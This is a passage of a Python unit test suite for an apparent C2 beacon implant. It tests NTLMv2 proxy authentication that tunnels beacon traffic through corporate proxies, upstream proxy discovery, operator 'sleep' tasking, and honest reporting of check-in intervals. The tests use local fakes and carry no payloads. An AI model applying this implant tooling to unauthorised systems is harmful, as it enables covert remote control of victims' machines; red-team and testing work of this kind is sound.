        self.assertEqual(_NtlmProxyRelay._split_identity("alice@corp.local", ""),
                         ("alice", "corp.local"))

    def test_explicit_domain_wins(self):
        from software.c2.beacon import _NtlmProxyRelay
        self.assertEqual(_NtlmProxyRelay._split_identity("CORP\\alice", "OTHER"),
                         ("CORP\\alice", "OTHER"))

    def test_bare_username(self):
        from software.c2.beacon import _NtlmProxyRelay
        self.assertEqual(_NtlmProxyRelay._split_identity("alice", ""),
                         ("alice", ""))

    def test_workstation_defaults_to_hostname(self):
        from software.c2.beacon import _NtlmProxyRelay
        relay = _NtlmProxyRelay("proxy.corp", 8080, "alice", "pw")
        self.assertTrue(relay._workstation)
        self.assertNotEqual(relay._workstation, "WORK")

    def test_identity_property(self):
        from software.c2.beacon import _NtlmProxyRelay
        relay = _NtlmProxyRelay("proxy.corp", 8080, "CORP\\alice", "pw")
        self.assertEqual(relay.identity, "CORP\\alice")
        self.assertEqual(_NtlmProxyRelay("p", 1, "bob", "pw").identity, "bob")


class TestNtlmMessages(unittest.TestCase):
    def _relay(self, user="CORP\\alice", password="Passw0rd!", **kw):
        from software.c2.beacon import _NtlmProxyRelay
        return _NtlmProxyRelay("proxy.corp", 8080, user, password, **kw)

    def test_type1_structure(self):
        msg = self._relay()._make_type1()
        self.assertEqual(len(msg), 32)
        self.assertEqual(msg[0:8], b"NTLMSSP\x00")
        self.assertEqual(struct.unpack_from("<I", msg, 8)[0], 1)
        flags = struct.unpack_from("<I", msg, 12)[0]
        self.assertTrue(flags & 0x00000001, "NEGOTIATE_UNICODE must be set")
        self.assertTrue(flags & 0x00000200, "NEGOTIATE_NTLM must be set")
        self.assertTrue(flags & 0x00080000, "EXTENDED_SESSIONSECURITY must be set")

    def test_type3_carries_domain_user_workstation(self):
        relay = self._relay(workstation="LAPTOP7")
        fake = _FakeNtlmProxy()
        parsed = _parse_type3(relay._make_type3(fake._make_type2()))

        self.assertEqual(parsed["signature"], b"NTLMSSP\x00")
        self.assertEqual(parsed["type"], 3)
        self.assertEqual(parsed["domain"], "CORP")
        self.assertEqual(parsed["user"], "alice")
        self.assertEqual(parsed["workstation"], "LAPTOP7")

    def test_type3_session_key_empty_without_key_exch(self):
        """A populated session key without NEGOTIATE_KEY_EXCH gets us rejected."""
        relay = self._relay()
        msg = relay._make_type3(_FakeNtlmProxy()._make_type2())
        parsed = _parse_type3(msg)

        self.assertEqual(parsed["session_key"], b"")
        self.assertFalse(parsed["flags"] & 0x40000000,
                         "NEGOTIATE_KEY_EXCH must not be set")

    def test_type3_lm_response_empty(self):
        parsed = _parse_type3(self._relay()._make_type3(
            _FakeNtlmProxy()._make_type2()))
        self.assertEqual(parsed["lm"], b"")

    def test_type3_nt_response_is_ntlmv2_blob(self):
        relay = self._relay()
        fake = _FakeNtlmProxy()
        parsed = _parse_type3(relay._make_type3(fake._make_type2()))

        nt = parsed["nt"]
        # 16-byte NTProofStr + blob(28 bytes fixed + target info + 4 byte trailer)
        self.assertGreater(len(nt), 16 + 28)
        blob = nt[16:]
        self.assertEqual(blob[0:4], b"\x01\x01\x00\x00", "blob version header")
        self.assertIn(b"T\x00E\x00S\x00T\x00", blob, "target info echoed back")

    def test_type3_nt_proof_verifies(self):
        """Recompute the NTProofStr the way a server would and compare."""
        from software.c2.beacon import _NtlmProxyRelay

        relay = self._relay(user="CORP\\alice", password="Passw0rd!")
        fake = _FakeNtlmProxy()
        parsed = _parse_type3(relay._make_type3(fake._make_type2()))

        nt_proof, blob = parsed["nt"][:16], parsed["nt"][16:]
        nt_hash = _NtlmProxyRelay._md4("Passw0rd!".encode("utf-16-le"))
        ntv2 = _NtlmProxyRelay._hmac_md5(
            nt_hash, ("ALICE" + "CORP").encode("utf-16-le"))
        expected = _NtlmProxyRelay._hmac_md5(ntv2, fake.challenge + blob)

        self.assertEqual(nt_proof, expected)

    def test_type3_offsets_are_within_message(self):
        msg = self._relay()._make_type3(_FakeNtlmProxy()._make_type2())
        for offset in (12, 20, 28, 36, 44, 52):
            length, _, off = struct.unpack_from("<HHI", msg, offset)
            self.assertLessEqual(off + length, len(msg),
                                 f"field at header offset {offset} runs past end")

    def test_type3_rejects_malformed_challenge(self):
        relay = self._relay()
        with self.assertRaises(ValueError):
            relay._make_type3(b"garbage")
        with self.assertRaises(ValueError):
            relay._make_type3(b"NOTNTLM\x00" + b"\x00" * 40)


class TestNtlmRelayTunnel(unittest.TestCase):
    """End-to-end: local CONNECT client -> relay -> fake NTLM proxy -> echo."""

    def setUp(self):
        self.proxy = None
        self.relay = None

    def tearDown(self):
        if self.relay:
            self.relay.stop()
        if self.proxy:
            self.proxy.stop()

    def _setup(self, **proxy_kw):
        from software.c2.beacon import _NtlmProxyRelay

        self.proxy = _FakeNtlmProxy(**proxy_kw)
        self.proxy.start()
        self.relay = _NtlmProxyRelay(
            "127.0.0.1", self.proxy.port, "CORP\\alice", "Passw0rd!",
            workstation="LAPTOP7")
        self.relay.start()
        return self.relay

    def _connect(self, target="example.com:443"):
        sock = socket.create_connection(("127.0.0.1", self.relay.port), timeout=10)
        sock.settimeout(10)
        sock.sendall(
            f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode())
        status = _read_line(sock)
        while _read_line(sock):
            pass
        return sock, status

    def test_tunnel_established_after_ntlm_handshake(self):
        self._setup()
        sock, status = self._connect()
        self.addCleanup(sock.close)

        self.assertIn("200", status)
        sock.sendall(b"beacon-payload")
        self.assertEqual(sock.recv(64), b"beacon-payload")

    def test_relay_sent_correct_credentials(self):
        self._setup()
        sock, _ = self._connect()
        self.addCleanup(sock.close)
        sock.sendall(b"x")
        sock.recv(16)

        self.assertIsNotNone(self.proxy.type1, "Type 1 never arrived")
        self.assertIsNotNone(self.proxy.type3, "Type 3 never arrived")
        parsed = _parse_type3(self.proxy.type3)
        self.assertEqual(parsed["domain"], "CORP")
        self.assertEqual(parsed["user"], "alice")
        self.assertEqual(parsed["workstation"], "LAPTOP7")

    def test_handshake_uses_single_connection(self):
        """Type 1 and Type 3 must share one TCP connection or NTLM fails."""
        self._setup()
        sock, status = self._connect()
        self.addCleanup(sock.close)

        self.assertIn("200", status)
        self.assertEqual(self.proxy.connections, 1)

    def test_reconnects_when_proxy_closes_after_407(self):
        self._setup(close_after_407=True)
        sock, status = self._connect()
        self.addCleanup(sock.close)

        self.assertIn("200", status)
        self.assertEqual(self.proxy.connections, 2,
                         "relay should have opened a fresh connection")
        sock.sendall(b"ping")
        self.assertEqual(sock.recv(16), b"ping")

    def test_passthrough_when_proxy_needs_no_auth(self):
        self._setup(require_auth=False)
        sock, status = self._connect()
        self.addCleanup(sock.close)

        self.assertIn("200", status)
        self.assertIsNone(self.proxy.type3, "no NTLM handshake should happen")
        sock.sendall(b"direct")
        self.assertEqual(sock.recv(16), b"direct")

    def test_large_transfer_not_truncated(self):
        """Guards the _bridge() fix: both directions must be joined.

        The client half-closes after sending, exactly like an HTTP client that
        has finished its request. If _bridge() only joins the client->upstream
        thread, the caller's finally-block closes both sockets and the response
        gets truncated.
        """
        self._setup()
        sock, _ = self._connect()
        self.addCleanup(sock.close)

        payload = os.urandom(256 * 1024)
        sock.sendall(payload)
        sock.shutdown(socket.SHUT_WR)

        received = b""
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            received += chunk
        self.assertEqual(len(received), len(payload),
                         "response truncated — bridge closed too early")
        self.assertEqual(received, payload)

    def test_non_connect_request_rejected(self):
        self._setup()
        sock = socket.create_connection(("127.0.0.1", self.relay.port), timeout=10)
        self.addCleanup(sock.close)
        sock.settimeout(10)
        sock.sendall(b"GET /  HTTP/1.1\r\nHost: x\r\n\r\n")

        self.assertIn("405", _read_line(sock))

    def test_stop_closes_listener(self):
        relay = self._setup()
        port = relay.port
        relay.stop()
        self.relay = None

        with self.assertRaises((ConnectionRefusedError, OSError)):
            socket.create_connection(("127.0.0.1", port), timeout=2).close()

    def test_stop_shuts_the_listener_down_before_closing_it(self):
        # Closing a descriptor another thread is blocked in accept() on is
        # undefined in POSIX: macOS wakes the accept, Linux leaves the socket
        # bound and ACCEPTING until it returns. So on Linux the operator
        # stops the relay and the target keeps an open port. shutdown()
        # wakes a blocked accept on Linux (on macOS it raises ENOTCONN on a
        # listener and close() does the waking); close() alone does not.
        #
        # A recording proxy on `relay._server`, not a monkeypatch on the
        # socket: socket objects use __slots__ and reject attribute
        # assignment (measured), and this way the test pins the ORDER, which
        # is the whole property -- shutdown after close would fix nothing.
        class _Recorder:
            def __init__(self, inner):
                self._inner, self.calls = inner, []

            def shutdown(self, how):
                self.calls.append("shutdown")
                return self._inner.shutdown(how)

            def close(self):
                self.calls.append("close")
                return self._inner.close()

            def __getattr__(self, name):
                return getattr(self._inner, name)

        relay = self._setup()
        recorder = _Recorder(relay._server)
        relay._server = recorder
        relay.stop()
        self.relay = None
        self.assertEqual(recorder.calls, ["shutdown", "close"])


class TestBeaconNtlmWiring(unittest.TestCase):
    def _ntlm_config(self, **ntlm):
        cfg = {"mode": "auto", "url": "", "ntlm": {
            "enabled": True, "host": "proxy.corp.local", "port": 8080,
            "username": "CORP\\alice", "password": "Passw0rd!",
        }}
        cfg["ntlm"].update(ntlm)
        return _make_config(proxy=cfg)

    def test_relay_becomes_session_proxy(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config())
        b._init_proxy()
        self.addCleanup(b.stop)

        self.assertIsNotNone(b._ntlm_relay)
        self.assertEqual(b._proxy_session.proxies["https"], b._ntlm_relay.url)
        self.assertEqual(b._proxy_session.proxies["http"], b._ntlm_relay.url)

    def test_disabled_ntlm_is_ignored(self):
        from software.c2.beacon import Beacon

        b = Beacon(_make_config(proxy={"mode": "none", "ntlm": {"enabled": False}}))
        b._init_proxy()
        self.assertIsNone(b._ntlm_relay)

    def test_missing_credentials_skips_relay(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config(username="", password=""))
        b._init_proxy()
        self.addCleanup(b.stop)
        self.assertIsNone(b._ntlm_relay)

    def test_no_upstream_and_no_discovery_skips_relay(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config(host=""))
        with patch.object(b._proxy, "discover_all", return_value=[]):
            b._init_proxy()
        self.addCleanup(b.stop)
        self.assertIsNone(b._ntlm_relay)

    def test_upstream_discovered_when_host_omitted(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config(host=""))
        discovered = [{"url": "http://autoproxy.corp:3128", "is_pac": False}]
        with patch.object(b._proxy, "discover_all", return_value=discovered):
            b._init_proxy()
        self.addCleanup(b.stop)

        self.assertIsNotNone(b._ntlm_relay)
        self.assertEqual(b._ntlm_relay.upstream_url, "http://autoproxy.corp:3128")

    def test_proxy_mode_none_skips_relay(self):
        from software.c2.beacon import Beacon

        cfg = self._ntlm_config()
        cfg["c2"]["proxy"]["mode"] = "none"
        b = Beacon(cfg)
        b._init_proxy()
        self.addCleanup(b.stop)
        self.assertIsNone(b._ntlm_relay)

    def test_proxyinfo_reports_relay(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config())
        b._init_proxy()
        self.addCleanup(b.stop)

        out = b._exec_proxyinfo()
        self.assertIn("NTLM relay: active", out)
        self.assertIn("proxy.corp.local:8080", out)
        self.assertIn("CORP\\alice", out)

    def test_system_info_reports_upstream_not_localhost(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config())
        b._init_proxy()
        self.addCleanup(b.stop)

        active = b._system_info()["proxy_active"]
        self.assertIn("proxy.corp.local:8080", active)
        self.assertNotIn("127.0.0.1", active)

    def test_stop_tears_down_relay(self):
        from software.c2.beacon import Beacon

        b = Beacon(self._ntlm_config())
        b._init_proxy()
        port = b._ntlm_relay.port
        b.stop()

        self.assertIsNone(b._ntlm_relay)
        with self.assertRaises((ConnectionRefusedError, OSError)):
            socket.create_connection(("127.0.0.1", port), timeout=2).close()


class TestTheReportedIntervalIsTheOneItHonours(unittest.TestCase):
    """What the beacon says about its own check-in rate has to be true.

    `_jittered_sleep` has ended in `time.sleep(max(10, delay))` since the
    initial commit, so a configured interval below ten seconds was simply
    ignored — while the beacon went on reporting the configured number.
    The server sizes its freshness windows from that report (`online`
    under `interval * 2`, `stale` under `interval * 5`), so with an
    interval of 2 a perfectly healthy beacon checked in every 10.1
    seconds against a 10-second offline line and flapped between online
    and offline for ever.

    Measured against the running demo environment before this was fixed:
    reported interval 2, real period 10.0–10.1 s, and the interface
    raising "Agent Offline" then "Agent Back Online" on every cycle for
    all four agents.
    """

    FLOOR = 10

    def _beacon(self, interval):
        from software.c2.beacon import Beacon

        return Beacon({"c2": {
            "beacon_interval_seconds": interval,
            "jitter_percent": 0,
            "encryption_key": base64.b64encode(os.urandom(32)).decode(),
            "proxy": {"mode": "none"},
            "https": {"enabled": False},
            "dns": {"enabled": False, "domain": "", "resolver": "1.1.1.1"},
        }})

    def test_a_configured_interval_below_the_floor_is_raised_not_hidden(self):
        for configured in (1, 2, 5, 9):
            with self.subTest(configured=configured):
                beacon = self._beacon(configured)
                self.assertEqual(beacon.interval, self.FLOOR,
                                 "a configured %ds is still reported as %ds "
                                 "and will not be honoured"
                                 % (configured, beacon.interval))

    def test_an_interval_above_the_floor_is_left_alone(self):
        for configured in (10, 11, 300):
            with self.subTest(configured=configured):
                self.assertEqual(self._beacon(configured).interval,
                                 configured)

    def test_an_interval_no_schedule_can_mean_is_refused(self):
        # The floor was the only bound. `yaml` resolves `.inf` to a float
        # infinity and `float("1e400")` -- what `sleep 1e400` hands this
        # -- is `inf` as well, so `self.interval` became a number the
        # beacon multiplies out in two places: `_jittered_sleep` and the
        # way out's arithmetic, where `int(inf)` raises `OverflowError`
        # on the beacon thread inside a loop with no guard. A 400-digit
        # yaml integer is worse still: `float()` raises there rather
        # than answering `inf`, and that was not caught at all.
        from software.c2.beacon import _MAX_INTERVAL, _clamp_interval

        self.assertEqual(_clamp_interval(float("inf")), _MAX_INTERVAL)
        self.assertEqual(_clamp_interval(_MAX_INTERVAL + 1), _MAX_INTERVAL)
        self.assertEqual(_clamp_interval(float("nan")), 300.0)
        self.assertEqual(_clamp_interval(10 ** 400), 300.0)
        self.assertEqual(_clamp_interval(float("-inf")), self.FLOOR)
        # And the ceiling is past every bound this design reasons about,
        # so an ordinary long interval is still the operator's.
        self.assertEqual(_clamp_interval(86400), 86400)
        self.assertEqual(_clamp_interval(604800), 604800)
        # Through the two ways in, as an operator meets them.
        self.assertEqual(self._beacon(float("inf")).interval, _MAX_INTERVAL)
        beacon = self._beacon(300)
        beacon._process_tasking({"cmd": "sleep", "args": "1e400"})
        self.assertEqual(beacon.interval, _MAX_INTERVAL)

    def test_the_answer_names_the_bound_that_cut_the_value(self):
        # The clamp is said rather than silent -- that is this class's
        # whole subject -- and both messages named only the floor, so the
        # ceiling added later re-opened the species in the same sentence:
        # an operator who asked for thirty days was told the beacon kept
        # a year "because the floor is 10s".
        from software.c2.beacon import _MAX_INTERVAL, _interval_note

        self.assertEqual(_interval_note(300, 300.0), "")
        self.assertIn("the floor is 10s", _interval_note(5, 10.0))
        self.assertIn("the ceiling is %ds" % _MAX_INTERVAL,
                      _interval_note(10 ** 12, float(_MAX_INTERVAL)))
        self.assertIn("not an interval",
                      _interval_note(float("nan"), 300.0))
        # And through the verb an operator types, which is where it is
        # read.
        beacon = self._beacon(300)
        beacon.https_enabled = True
        sent = []
        with patch.object(beacon, "_send_result_https",
                          side_effect=lambda *a, **k: sent.append(a)):
            beacon._process_tasking({"cmd": "sleep", "args": "2592000",
                                     "id": "t1"})
            self.assertEqual(beacon.interval, 2592000,
                             "thirty days is inside the ceiling and is the "
                             "operator's own number")
            beacon._process_tasking({"cmd": "sleep", "args": "1e12",
                                     "id": "t2"})
        said = " ".join(str(part) for call in sent for part in call)
        self.assertIn("the ceiling is", said,
                      "the answer blames the floor for a value the ceiling "
                      "cut: %r" % (said,))
        self.assertNotIn("the floor is", said)

    def test_what_it_reports_is_what_it_sleeps(self):
        # The property, stated once: the number in a check-in is the
        # number the server may size its windows from.
        beacon = self._beacon(2)
        reported = beacon._system_info()["interval"]
        slept = []
        with patch("software.c2.beacon.time.sleep", slept.append):
            beacon._jittered_sleep()
        self.assertEqual(len(slept), 1)
        self.assertAlmostEqual(slept[0], reported, delta=0.01,
                               msg="it reports %r and sleeps %r"
                                   % (reported, slept[0]))

    def test_the_sleep_command_cannot_set_a_value_below_the_floor(self):
        # The second way in. An operator typing `sleep 1` got the same lie
        # from a different direction.
        beacon = self._beacon(300)
        beacon._process_tasking({"cmd": "sleep", "args": "1"})
        self.assertEqual(beacon.interval, self.FLOOR)

    def test_the_sleep_command_says_when_it_raised_the_value(self):
        # Silently clamping is what caused this in the first place, so an
        # operator who asks for two seconds has to be told they got ten.
        #
        # Caught at the result the beacon sends, not at the return value:
        # `_process_tasking` returns None and hands its output to
        # `_send_result_*`, which is where an operator would read it.
        beacon = self._beacon(300)
        # A result is only sent if some transport is enabled, and the
        # helper above switches them all off so a test never touches the
        # network. This one needs the reporting path, not the transport.
        beacon.https_enabled = True
        sent = []
        with patch.object(beacon, "_send_result_https",
                          side_effect=lambda *a, **k: sent.append(a)):
            beacon._process_tasking({"cmd": "sleep", "args": "2",
                                     "id": "t1"})

        self.assertTrue(sent, "the command reported nothing at all")
        text = " ".join(str(part) for part in sent[0])
        self.assertIn("10", text, "the reply does not say what it will use")
        self.assertIn("2", text,
                      "the reply does not mention what was asked for")
        self.assertIn("floor", text.lower(),
                      "the reply does not say why the value changed")

    def test_the_server_window_now_covers_the_real_period(self):
        # The arithmetic that was wrong: with a reported 2, `online` was
        # 4 s and `stale` ended at 10 s, against a real 10.1 s period.
        beacon = self._beacon(2)
        reported = beacon._system_info()["interval"]
        self.assertGreater(reported * 2, self.FLOOR * 1.2,
                           "the online window is still shorter than one "
                           "check-in interval plus jitter")


if __name__ == "__main__":
    unittest.main()
